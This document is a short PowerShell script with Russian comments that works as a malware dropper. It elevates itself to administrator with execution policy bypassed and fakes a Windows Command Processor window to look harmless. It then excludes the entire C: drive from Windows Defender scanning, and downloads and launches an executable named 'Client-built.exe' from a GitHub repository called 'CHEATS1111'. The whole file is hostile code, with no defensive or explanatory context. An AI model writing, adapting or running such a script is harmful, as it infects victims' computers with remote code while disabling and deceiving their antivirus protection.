# Проверка прав администратора и перезапуск от имени администратора
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Start-Process PowerShell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

# Имитация интерфейса CMD
$Host.UI.RawUI.WindowTitle = "Windows Command Processor"
$Host.UI.RawUI.BackgroundColor = "Black"
$Host.UI.RawUI.ForegroundColor = "White"
Clear-Host
Write-Host "Microsoft Windows [Version 10.0.19045.4412]"
Write-Host "(c) Microsoft Corporation. All rights reserved."
Write-Host ""

# Добавление исключения в Windows Defender для диска C:
Add-MpPreference -ExclusionPath "C:\"

# Загрузка файла из GitHub во временную папку
$tempPath = $env:TEMP
$fileUrl = "https://github.com/CHEATS1111/a/raw/main/Client-built.exe"
$localFile = Join-Path $tempPath "Client-built.exe"
Invoke-WebRequest -Uri $fileUrl -OutFile $localFile

# Запуск скачанного файла
Start-Process $localFile

Write-Host "C:\>"